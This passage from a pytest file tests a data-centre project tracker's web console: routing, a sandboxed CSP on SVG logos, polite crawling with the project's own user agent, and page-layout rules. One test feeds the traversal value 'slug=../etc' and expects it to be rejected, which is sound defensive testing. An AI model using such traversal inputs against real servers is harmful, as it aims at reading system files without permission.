    address, _ = server
    _status, data = request(address, "/api/dataset")
    pid = data["projects"][0]["id"]
    status, body = request(address, f"/projects/{pid}/sources")
    assert status == 200
    assert f"window.DC_PROJECT={pid}" in body
    assert 'window.DC_SUB="sources"' in body
    assert 'window.DC_SUB=""' in request(address, f"/projects/{pid}")[1]
    assert request(address, f"/projects/{pid}/claims")[0] == 404


def test_a_company_logo_is_served_under_a_policy_that_runs_nothing(server, monkeypatch):
    """An SVG opened directly in a tab must not run script under the console's origin."""
    from tracker import company_logo

    address, _ = server
    seen = {}

    def fake(slug, domain, **kw):
        seen.update(slug=slug, domain=domain)
        return b"<svg xmlns='http://www.w3.org/2000/svg'/>", "image/svg+xml"

    monkeypatch.setattr(company_logo, "logo", fake)
    headers = headers_for(address, "/api/company-logo?slug=microsoft")
    assert headers["content-type"] == "image/svg+xml"
    assert "sandbox" in headers["content-security-policy"]
    assert "default-src 'none'" in headers["content-security-policy"]
    assert seen == {"slug": "microsoft", "domain": "microsoft.com"}


def test_no_logo_is_a_404_the_page_draws_initials_for(server, monkeypatch):
    from tracker import company_logo

    address, _ = server
    monkeypatch.setattr(company_logo, "logo", lambda *a, **kw: None)
    assert request(address, "/api/company-logo?slug=microsoft")[0] == 404
    assert request(address, "/api/company-logo?slug=nobody-at-all")[0] == 404
    assert request(address, "/api/company-logo?slug=../etc")[0] == 400


def test_the_reader_does_not_knock_on_a_closed_publisher(seeded_db, reader_dirs, monkeypatch):
    """The crawl leaves a publisher that challenges every client alone; so does a click."""
    from tracker.webui import article

    def refuse(url):
        raise AssertionError("fetched a closed publisher")

    monkeypatch.setattr(article, "_closed", lambda session, url: True)
    monkeypatch.setattr(article, "_get", refuse)
    found = _load(seeded_db, FAIRWATER, reader_dirs)
    # Falls back to the stored text rather than an empty pane.
    assert found.via in ("text", "excerpt")
    assert "900 MW" in found.body


def test_the_reader_sends_the_projects_own_user_agent(monkeypatch):
    """It used to send a Chrome string — the one request a publisher could not attribute."""
    import httpx

    from tracker.config import get_settings
    from tracker.webui import article

    monkeypatch.setenv("TRACKER_USER_AGENT", "dc-tracker/test (+https://example.com/crawler)")
    get_settings.cache_clear()
    monkeypatch.setitem(sys.modules, "curl_cffi", None)  # take the httpx path
    sent = {}

    response = httpx.Response(
        200,
        content=b"<html><body>hello</body></html>",
        headers={"content-type": "text/html; charset=utf-8"},
    )

    def fake_get(url, **kw):
        sent.update(kw.get("headers") or {})
        return response

    monkeypatch.setattr(httpx, "get", fake_get)
    article._get("https://news.example.com/a")
    assert sent["user-agent"] == "dc-tracker/test (+https://example.com/crawler)"


def test_the_projects_table_fits_the_page_and_pins_its_header():
    """The client's reader scrolled sideways on a 1,456px screen and lost the column
    names a screen down (2026-10-21). The default table now fits: it is not a
    sideways scroller, its layout is fixed, and its header sticks under the app
    header. A scroll container would make the sticky header stick to it instead of
    the page, so the wrapper's `overflow: visible` is what the pin rests on."""
    css = (assets.STATIC_ROOT / "app.css").read_text(encoding="utf-8")
    app = (assets.STATIC_ROOT / "app.js").read_text(encoding="utf-8")

    def rule(selector: str) -> str:
        match = re.search(re.escape(selector) + r"\s*\{([^}]*)\}", css)
        assert match, f"{selector} is gone from app.css"
        return match.group(1)

    assert "overflow: visible" in rule(".dc-fit.mrd-table-wrap")
    assert "table-layout: fixed" in rule(".dc-fit-table")
    header = rule(".dc-fit-table thead th")
    assert "position: sticky" in header and "var(--dc-header-h" in header
    assert 'containerClassName=${fit ? "dc-fit" : ""}' in app
    assert 'className=${fit ? "dc-fit-table" : ""}' in app


def test_the_project_page_reads_in_an_investors_order():
    """Client review, 2026-10-21: the page was eight modules in the order they were
    built, "very long", with twelve narrow fields taking a screen and a half. It now
    opens with the summary, then capacity, parties and delay risk, then the evidence,
    and the history, comparisons and citations start closed. The twelve fields are
    two columns of one-line facts rather than three-column rows.

    "Exposed to" — rules for the campus's place — follows the obstacles, as its own
    section rather than inside theirs (`views-rules.js`)."""
    app = (assets.STATIC_ROOT / "app.js").read_text(encoding="utf-8")
    css = (assets.STATIC_ROOT / "app.css").read_text(encoding="utf-8")
    block = re.search(r"const PAGE_SECTIONS = \[(.*?)\n\];", app, re.S)
    assert block, "PAGE_SECTIONS is gone from app.js"
    ids = re.findall(r'id: "([a-z]+)"', block.group(1))
    assert ids == [
        "summary",
        "tranches",
        "parties",
        "risk",
        "rules",
        "fields",
        "progress",
        "context",
        "citations",
    ]
    closed = set(re.findall(r'\{ id: "([a-z]+)"[^}]*closed: true', block.group(1)))
    assert closed == {"progress", "context", "citations"}
    assert "dc-field-row" not in app and ".dc-field-row" not in css
    # The tranches follow the same layout: one line per section, notes behind it.
    assert "dc-blockrow" not in app and ".dc-blockrow" not in css
    assert re.search(r"\.dc-tr-line\s*\{", css) and "function TrancheRow(" in app
    # ...and the headline, bar and list sit in one card, like the summary's figures.
    assert re.search(r"\.dc-tr-card\s*\{[^}]*border:", css) and 'class="dc-tr-card"' in app
    facts = re.search(r"\.dc-facts\s*\{([^}]*)\}", css)
    assert facts and "repeat(2, minmax(0, 1fr))" in facts.group(1)
